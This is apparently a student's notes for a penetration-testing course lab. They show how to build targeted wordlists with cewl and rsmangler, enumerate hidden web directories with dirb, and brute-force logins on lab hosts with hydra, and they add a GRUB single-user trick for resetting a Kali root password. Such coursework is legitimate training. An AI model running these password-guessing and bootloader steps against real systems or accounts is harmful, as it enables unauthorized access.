If we are doing an nslookup for something but it returns NXDOMAIN use the following example: `nslookupup 10.0.5.23 10.0.5.22'
> this will allow you to nslookup on a specific dns server for a specific IP

How to make a custom wordlist with [https://null-byte.wonderhowto.com/how-to/hack-like-pro-crack-passwords-part-5-creating-custom-wordlist-with-cewl-0158855/](cewl)

Cewl syntax for scrapping websites: `cewl -w samwise.txt -d 1 -m 5 http://10.0.5.21/bios/samwise/`
> -w is to write to a specific file

> -d is how many pages deep into the website you need to go

> -m is the minimum amount of characters in the word

Use `dirb (http://site)` to find any hidden directories

> make sure to look at all results

How to [https://www.putorius.net/brute-force-attacks-hydra-rsmangler.html](brute force) with hydra


## Breaking into kali:

* Reboot your kali box and hit spacebar to open the boot menu
* press e on kali GNU/Linux
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/618e43ff-3f33-4f3c-9002-19bef1a53179)

* Add `single init=/bin/bash` to the end of the linux line. This sets the linux box into single user mode in bash
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/efff6d94-9a86-4796-8dee-795b3fd93b94)

### Set root password
* Press `control + x`

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/bad7d565-87b7-4c56-9cf7-c74bbeecbf65)


* Remount root
> * `mount -rw -o remount /`
> * `passwd`

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/f007d2d4-ae2e-4d98-ad4d-30cc3be7d845)

* Reboot and you should be able to login as root

## Password Guessing

Deliverable 1. Provide a screenshot that shows the lookup and reported hostname.
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/247946c1-8cf7-4281-b380-b02a83402f9a)

### Cewl

* How to use cewl
* Template: `cewl http://(ip)/(location) -d (#) | grep (regex) > (file)`
* Example: `cewl http://10.0.5.21/bios/bilbo -d 1 | grep '[A-Z]' > bilbo.wordlist.txt`
* Flags:
> * -d (#) | depth

* Generating a wordlist with cewl
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/3c8dbefc-0693-4b87-9035-3c01218db5b7)

``` 
cewl http://10.0.5.21/bios/frodo -d 1 | grep '[A-Z]' > frodo.wordlist.txt
cewl http://10.0.5.21/bios/pippin -d 1 | grep '[A-Z]' > pippin.wordlist.txt
cewl http://10.0.5.21/bios/bilbo -d 1 | grep '[A-Z]' > bilbo.wordlist.txt
cewl http://10.0.5.21/bios/samwise -d 1 | grep '[A-Z]' > samwise.wordlist.txt 
```

* Manually double check password lists
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/f6d09d5f-0898-4d37-9ee1-24088b001d3c)


### RSMangler

* How to use RSMangler
* Template: `rsmangler --file (input_file) -m (min_length) -x (max_length) -p- -s -a -i -l -u -e --output (output_file)`
* Example: `rsmangler --file pippin.wordlist.txt -m 6 -x 15 -p -s -a -i -l -u -e --output pippin.rsmangled.txt`

```
rsmangler --file pippin.wordlist.txt -m 9 -x 12 -p -s -a -i -l -u -e --output pippin.rsmangled.txt
rsmangler --file bilbo.wordlist.txt -m 9 -x 12 -p -s -a -i -l -u -e --output bilbo.rsmangled.txt
rsmangler --file frodo.wordlist.txt -m 9 -x 12 -p -s -a -i -l -u -e --output frodo.rsmangled.txt
rsmangler --file samwise.wordlist.txt -m 9 -x 12 -p -s -a -i -l -u -e --output samwise.rsmangled.txt
```

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/5c391822-71e5-495e-a346-854d0ffa66bc)

Deliverable 2. Using what you have during the reconnaissance modules, run a scan to determine any listening tcp services to include the service versions. Provide a screenshot of both your command and results.

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/500d1c6b-6b85-4133-8a18-7bc38bfb850e)

Deliverable 3.  Let's see if we can get a little more information on your website such as hidden directories.  Research the dirb command and run it against the webserver. Turn off recursion. Provide a screenshot of anything secret you've found.

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/5068d480-1f8c-414c-8232-073d30984ff9)

`dirb http://10.0.5.21 -r`

Deliverable 4.  Provide a screenshot that displays a prompt when attempting to access a protected directory.
💡 Kali has multiple tools to script password guessing logins. Medusa, ncrack and hydra are all options. Take a few minutes to assess all three tools and pick one.  Feel free to try another tool, though hydra should work for this lab (tested and verified).

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/0231168d-0f58-46b1-90a3-02c98e76fa5a)

Deliverable 5.  For at least 3 shire staff, bypass authentication on the protected directory using the tool of your choice.  Provide screenshot(s) showing the tool execution and the guessed password. (Make sure you validate all of these work)

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/2f3c4faf-c0e7-4ec9-b04d-ddea078b7b46)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/b179210d-0077-4290-aa5c-02884bff8c30)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/08effd28-906b-4283-9a34-2169c553558f)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/a4a52c86-bdee-437b-961d-b01b539e2441)

```
hydra -l frodo -P frodo.rsmangled.txt -s 80 -f 10.0.5.21 http-get /admin/ 
hydra -l bilbo -P bilbo.rsmangled.txt -s 80 -f 10.0.5.21 http-get /admin/ 
hydra -l samwise -P samwise.rsmangled.txt -s 80 -f 10.0.5.21 http-get /admin/ 
hydra -l pippin -P pippin.rsmangled.txt -s 80 -f 10.0.5.21 http-get /admin/
```

Deliverable 6.  Submit screenshots of your tool of choice reporting successful ssh password guesses of at least 3 member's linux accounts.
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/8a97cf2f-01be-48de-b2d5-8fe578915ac3)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/5f48c0e5-295a-400d-8554-23bc10063a2e)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/c7e4be91-28d9-4d37-ae01-edcfe89a31c2)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/64038b86-60bb-45b7-bb57-d76078a1b8fa)

```
hydra -l frodo.baggins -P frodo.rsmangled.txt -s 80 -f 10.0.5.21 http-get /cgi-bin/ 
hydra -l bilbo.baggins -P bilbo.rsmangled.txt -s 80 -f 10.0.5.21 http-get /cgi-bin/ 
hydra -l samwise.gamgee -P samwise.rsmangled.txt -s 80 -f 10.0.5.21 http-get /cgi-bin/ 
hydra -l pippin.took -P pippin.rsmangled.txt -s 80 -f 10.0.5.21 http-get /cgi-bin/ 
```


### Hydra using HTTP

* Template: `hydra -l (username) -P (wordlist) -s (port) -f (ip) http-get /(page)/`
* EX: `hydra -l frodo -P samwise.rsmangled.txt -s 80 -f 10.0.5.21 http-get /admin/`
* Flags:
> * -l login/username
> * -P  | File for wordlist
> * -s  | Port
> * -f   | Exit after the first found login/password pair
> * -t   | Run TASKS number of connects in parallel